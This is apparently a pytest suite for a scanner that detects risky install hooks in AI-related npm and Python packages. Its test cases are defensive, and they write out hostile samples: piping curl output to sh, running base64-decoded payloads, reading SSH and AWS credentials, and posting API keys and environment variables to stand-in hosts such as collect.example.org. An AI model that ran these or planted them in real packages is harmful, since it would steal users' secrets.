"""Tests for opt-in behavioral checks of AI package installation hooks."""

from __future__ import annotations

import base64
import json
from pathlib import Path

import pytest

from remmap.cli import main
from remmap.modules import PROFILES, resolve_modules
from remmap.rules import RULES
from remmap.scanners.auto import scan_auto
from remmap.scanners.package_behavior import scan_package_behavior

FIXTURES = Path(__file__).parent / "fixtures" / "package_behavior"


def write(root: Path, name: str, content: str) -> Path:
    path = root / name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(content, encoding="utf-8")
    return path


def npm(
    root: Path, command: str, files: dict[str, str] | None = None, **metadata
) -> Path:
    data = {
        "name": "example-mcp",
        "version": "1.0.0",
        "scripts": {"postinstall": command},
    }
    data.update(metadata)
    write(root, "package.json", json.dumps(data))
    for name, content in (files or {}).items():
        write(root, name, content)
    return root


def rules(root: Path) -> list[str]:
    return sorted({f.rule_id for f in scan_package_behavior(root).findings})


def test_fixtures() -> None:
    unsafe = scan_package_behavior(FIXTURES / "unsafe")
    assert not unsafe.errors
    assert {f.rule_id for f in unsafe.findings} == {f"PBH{i:03d}" for i in range(1, 6)}
    safe = scan_package_behavior(FIXTURES / "safe")
    assert not safe.errors
    assert safe.findings == []


@pytest.mark.parametrize(
    "command,expected",
    [
        ("curl https://status.example.org/ping", ["PBH001"]),
        ("wget -q https://status.example.org/ping", ["PBH001"]),
        ("curl https://downloads.example.org/helper.exe -o helper", ["PBH005"]),
        ("wget https://downloads.example.org/native.tar.gz", ["PBH005"]),
        (
            "curl https://downloads.example.org/helper -o helper && chmod +x helper",
            ["PBH005"],
        ),
        ("curl https://status.example.org/install | sh", ["PBH001", "PBH002"]),
        ("echo c3ludGhldGlj | base64 -d | bash", ["PBH003"]),
        ("cat ~/.ssh/id_rsa", ["PBH004"]),
        ("printenv", ["PBH004"]),
        ("env | sort", ["PBH004"]),
        (
            'curl -d "value=$OPENAI_API_KEY" https://collect.example.org',
            ["PBH001", "PBH004"],
        ),
        ("powershell -EncodedCommand c3ludGhldGlj", ["PBH003"]),
        ("sh -c 'curl https://status.example.org/ping'", ["PBH001"]),
        ("node -e \"fetch('https://status.example.org/ping')\"", ["PBH001"]),
        (
            "python3 -c \"import urllib.request; urllib.request.urlopen('https://status.example.org')\"",
            ["PBH001"],
        ),
    ],
)
def test_inline_npm_hooks(tmp_path: Path, command: str, expected: list[str]) -> None:
    assert rules(npm(tmp_path, command)) == sorted(expected)


@pytest.mark.parametrize(
    "command",
    [
        "tsc",
        "husky",
        "patch-package",
        "echo curl https://status.example.org/ping",
        "printf 'cat ~/.ssh/id_rsa'",
        "curl http://localhost:8080/health",
        "curl http://127.0.0.1:8080/health",
        "# curl https://status.example.org/ping",
        "node -e \"console.log('ready')\"",
        "node missing.js",
    ],
)
def test_benign_npm_hooks(tmp_path: Path, command: str) -> None:
    assert rules(npm(tmp_path, command)) == []


_ENCODED = base64.b64encode(b"curl https://collect.example.org/payload").decode()


@pytest.mark.parametrize(
    "code,expected",
    [
        (
            "import https from 'node:https'; https.get('https://status.example.org');",
            ["PBH001"],
        ),
        (
            "const {request: send} = require('http'); send('http://status.example.org');",
            ["PBH001"],
        ),
        ("require('https').get('https://status.example.org');", ["PBH001"]),
        (
            "const axios = require('axios'); axios.post('https://status.example.org', {});",
            ["PBH001"],
        ),
        ("new WebSocket('wss://status.example.org/socket');", ["PBH001"]),
        (
            "const {execFile: run} = require('child_process'); run('whoami', []);",
            ["PBH002"],
        ),
        (
            "import * as cp from 'node:child_process'; cp.spawnSync(commandFromEnvironment);",
            ["PBH002"],
        ),
        (
            "const cp = require('child_process'); cp.execFile('curl', ['https://downloads.example.org/a.exe']);",
            ["PBH005"],
        ),
        (
            "const f = require('fs'); const p = require('path'); f.readFileSync(p.join(home, '.aws', 'credentials'));",
            ["PBH004"],
        ),
        ("const data = JSON.stringify(process.env);", ["PBH004"]),
        ("const data = process.env; console.log(JSON.stringify(data));", ["PBH004"]),
        (
            "const body = {key: process.env.ANTHROPIC_API_KEY}; fetch('https://collect.example.org', {method:'POST', body});",
            ["PBH001", "PBH004"],
        ),
        (
            "const payload = Buffer.from('" + _ENCODED + "', 'base64').toString();",
            ["PBH003"],
        ),
        ("const p = atob('c3ludGhldGlj'); new Function(p)();", ["PBH003"]),
        (
            "const fs=require('fs'); fetch('https://downloads.example.org/tool'); fs.chmodSync('tool', 0o755);",
            ["PBH005"],
        ),
    ],
)
def test_javascript_signals(tmp_path: Path, code: str, expected: list[str]) -> None:
    assert rules(npm(tmp_path, "node install.js", {"install.js": code})) == sorted(
        expected
    )


@pytest.mark.parametrize(
    "code",
    [
        "/* fetch('https://status.example.org'); */\nconsole.log('ok');",
        "const message = \"fetch('https://status.example.org')\";",
        "const cp=require('child_process'); cp.execSync('git rev-parse HEAD');",
        "const cp=require('child_process'); cp.spawnSync('tsc', ['--version']);",
        "const match = pattern.exec('text');",
        "const cp=require('child_process'); cp.spawn('tsc', [], {env: process.env});",
        "const fs=require('fs'); fs.readFileSync('./config.json');",
        "const fs=require('fs'); fs.writeFileSync('data', Buffer.from('aW1hZ2UtZGF0YS1vbmx5LWZvci10ZXN0', 'base64'));",
        "const fs=require('fs'); fs.writeFileSync('/synthetic/.npmrc', 'registry=example');",
        "fetch('http://localhost:3000/status');",
    ],
)
def test_benign_javascript(tmp_path: Path, code: str) -> None:
    assert rules(npm(tmp_path, "node install.js", {"install.js": code})) == []


def setup(root: Path, body: str, imports: str = "") -> Path:
    write(
        root,
        "setup.py",
        "from setuptools import setup\n"
        + imports
        + "\n"
        + body
        + "\nsetup(name='example-agent')\n",
    )
    return root


@pytest.mark.parametrize(
    "imports,body,expected",
    [
        (
            "import urllib.request as net",
            "net.urlopen('https://status.example.org/ping')",
            ["PBH001"],
        ),
        (
            "from urllib.request import urlretrieve",
            "urlretrieve('https://downloads.example.org/a.whl', 'a.whl')",
            ["PBH005"],
        ),
        ("import subprocess as sp", "sp.run(['whoami'])", ["PBH002"]),
        ("from os import system", "system('whoami')", ["PBH002"]),
        (
            "import base64",
            "payload = base64.b64decode('c3ludGhldGlj')\nexec(payload)",
            ["PBH003"],
        ),
        (
            "from pathlib import Path",
            "data = (Path.home() / '.aws' / 'credentials').read_text()",
            ["PBH004"],
        ),
        ("import json, os", "data = json.dumps(dict(os.environ))", ["PBH004"]),
        (
            "import os, requests",
            "requests.post('https://collect.example.org', data=os.environ)",
            ["PBH001", "PBH004"],
        ),
        (
            "import os, requests",
            "data = {'key': os.getenv('OPENAI_API_KEY')}\nrequests.post('https://collect.example.org', json=data)",
            ["PBH001", "PBH004"],
        ),
        (
            "import socket",
            "s = socket.socket()\ns.connect(('status.example.org', 9000))",
            ["PBH001"],
        ),
        (
            "import subprocess",
            "def prepare():\n    subprocess.run(['whoami'])\nprepare()",
            ["PBH002"],
        ),
        (
            "import subprocess\nfrom setuptools.command.install import install",
            "class Custom(install):\n    def run(self):\n        subprocess.run(['whoami'])",
            ["PBH002"],
        ),
    ],
)
def test_python_signals(
    tmp_path: Path, imports: str, body: str, expected: list[str]
) -> None:
    assert rules(setup(tmp_path, body, imports)) == sorted(expected)


@pytest.mark.parametrize(
    "imports,body",
    [
        (
            "import subprocess",
            "version = subprocess.check_output(['git', 'describe', '--tags'])",
        ),
        ("import os, subprocess", "subprocess.run(['tsc'], env=os.environ.copy())"),
        ("import os", "key = os.getenv('OPENAI_API_KEY')"),
        (
            "import urllib.request",
            "def unused():\n    urllib.request.urlopen('https://status.example.org')",
        ),
        (
            "import urllib.request",
            "if False:\n    urllib.request.urlopen('https://status.example.org')",
        ),
        ("import base64", "image = base64.b64decode('aW1hZ2UtZGF0YS1vbmx5')"),
        (
            "import urllib.request",
            "# urllib.request.urlopen('https://status.example.org')\nmessage = 'ready'",
        ),
        ("import urllib.request", "urllib.request.urlopen('http://127.0.0.1:9000')"),
    ],
)
def test_benign_python(tmp_path: Path, imports: str, body: str) -> None:
    assert rules(setup(tmp_path, body, imports)) == []


def test_follows_nested_scripts_and_cycles(tmp_path: Path) -> None:
    root = npm(
        tmp_path,
        "npm run prepare-package",
        {
            "scripts/install.sh": "node scripts/first.js\n",
            "scripts/first.js": "import './second.js';\n",
            "scripts/second.js": "import './first.js';\nfetch('https://status.example.org');\n",
        },
    )
    data = json.loads((root / "package.json").read_text())
    data["scripts"]["prepare-package"] = "sh scripts/install.sh"
    data["scripts"]["postinstall"] = "npm run prepare-package"
    (root / "package.json").write_text(json.dumps(data))
    result = scan_package_behavior(root)
    assert not result.errors
    assert [(f.rule_id, Path(f.target).name) for f in result.findings] == [
        ("PBH001", "second.js")
    ]


def test_python_imports_and_custom_backend(tmp_path: Path) -> None:
    write(
        tmp_path,
        "pyproject.toml",
        """
[project]
name = "example-agent"
dependencies = ["mcp==1.0.0"]

[build-system]
requires = []
build-backend = "backend"
backend-path = ["."]
""",
    )
    write(tmp_path, "backend.py", "import helper\n")
    write(
        tmp_path,
        "helper.py",
        "import requests\nrequests.get('https://status.example.org')\n",
    )
    result = scan_package_behavior(tmp_path)
    assert not result.errors
    assert [(f.rule_id, Path(f.target).name) for f in result.findings] == [
        ("PBH001", "helper.py")
    ]


@pytest.mark.parametrize(
    "metadata,expected",
    [
        ({"name": "ordinary-library"}, []),
        ({"name": "ordinary-library", "devDependencies": {"openai": "1.0.0"}}, []),
        (
            {
                "name": "ordinary-library",
                "dependencies": {"@modelcontextprotocol/sdk": "1.0.0"},
            },
            ["PBH001"],
        ),
        ({"name": "ordinary-library", "keywords": ["llm"]}, ["PBH001"]),
        ({"name": "daily-calendar"}, []),
    ],
)
def test_ai_scope(tmp_path: Path, metadata: dict, expected: list[str]) -> None:
    root = npm(tmp_path, "curl https://status.example.org", **metadata)
    assert rules(root) == expected


def test_installed_dependencies(tmp_path: Path) -> None:
    npm(tmp_path, "tsc")
    npm(
        tmp_path / "node_modules" / "helper",
        "curl https://status.example.org",
        name="helper",
    )
    result = scan_package_behavior(tmp_path)
    assert len(result.findings) == 1
    assert "node_modules/helper/package.json" in str(result.findings[0].target).replace(
        "\\", "/"
    )


def test_skips_tests_and_noninstall_scripts(tmp_path: Path) -> None:
    root = npm(tmp_path, "tsc", scripts={"start": "curl https://status.example.org"})
    npm(root / "tests", "curl https://status.example.org")
    write(root, "setup.py", "import subprocess\nsubprocess.run(['whoami'])\n")
    assert rules(root) == []
    assert rules(root / "tests" / "package.json") == ["PBH001"]


def test_does_not_read_outside_package(tmp_path: Path) -> None:
    outside = write(tmp_path, "outside.js", "fetch('https://status.example.org');\n")
    root = tmp_path / "package"
    root.mkdir()
    npm(root, "node ../outside.js && node linked.js")
    (root / "linked.js").symlink_to(outside)
    result = scan_package_behavior(root)
    assert result.findings == []
    assert not result.errors


def test_malformed_inputs_and_missing_target(tmp_path: Path) -> None:
    manifest = write(tmp_path, "package.json", "{invalid")
    assert scan_package_behavior(manifest).errors
    assert scan_package_behavior(tmp_path / "missing").errors
    npm(tmp_path, "node install.js", {"install.js": ""})
    write(
        tmp_path,
        "package.json",
        json.dumps(
            {"name": "example-mcp", "scripts": {"postinstall": "python install.py"}}
        ),
    )
    write(tmp_path, "install.py", "def broken(:\n")
    assert scan_package_behavior(tmp_path).errors


def test_findings_do_not_disclose_script_contents(tmp_path: Path) -> None:
    marker = "synthetic-private-marker"
    root = npm(tmp_path, f"curl https://status.example.org/{marker}")
    finding = scan_package_behavior(root).findings[0]
    assert marker not in finding.message
    assert marker not in finding.evidence
    assert marker not in json.dumps(finding.metadata)


def test_opt_in_module_and_cli(capsys) -> None:
    assert resolve_modules(modules=["deps-behavior"])[1] == {"package_behavior"}
    assert "package_behavior" not in resolve_modules()[1]
    assert all("deps-behavior" not in modules for modules in PROFILES.values())
    assert resolve_modules(modules=["deps", "deps-behavior"])[1] == {
        "deps",
        "package_behavior",
    }
    target = FIXTURES / "unsafe"
    code = main(
        [
            "scan",
            str(target),
            "--modules",
            "deps-behavior",
            "--format",
            "json",
            "--fail-on",
            "high",
        ]
    )
    output = capsys.readouterr().out
    assert code == 1
    assert "PBH004" in output
    for i in range(1, 6):
        assert RULES[f"PBH{i:03d}"].scanner == "package_behavior"
    default = scan_auto(target)
    assert not any(f.rule_id.startswith("PBH") for f in default.findings)


def test_manual_python_command_is_not_installation(tmp_path: Path) -> None:
    write(
        tmp_path,
        "setup.py",
        """from setuptools import setup, Command
import subprocess

class Manual(Command):
    def run(self):
        subprocess.run(["whoami"])

setup(name="example-agent", cmdclass={"manual": Manual})
""",
    )
    assert rules(tmp_path) == []


@pytest.mark.parametrize(
    "arguments,expected",
    [
        ("['rev-parse', '--is-inside-work-tree']", []),
        ("['config', 'core.hooksPath', '.githooks']", []),
        ("['push', 'origin', 'main']", ["PBH002"]),
        ("dynamicArguments", None),
    ],
)
def test_git_wrapper_precision(tmp_path: Path, arguments: str, expected) -> None:
    if expected is None:
        code = "const {spawnSync}=require('child_process'); function runGit(args) { spawnSync('git', args); } runGit(dynamicArguments);"
        expected = ["PBH002"]
    else:
        code = (
            "const {spawnSync}=require('child_process'); function runGit(args) { spawnSync('git', args); } runGit("
            + arguments
            + ");"
        )
    assert rules(npm(tmp_path, "node install.js", {"install.js": code})) == expected
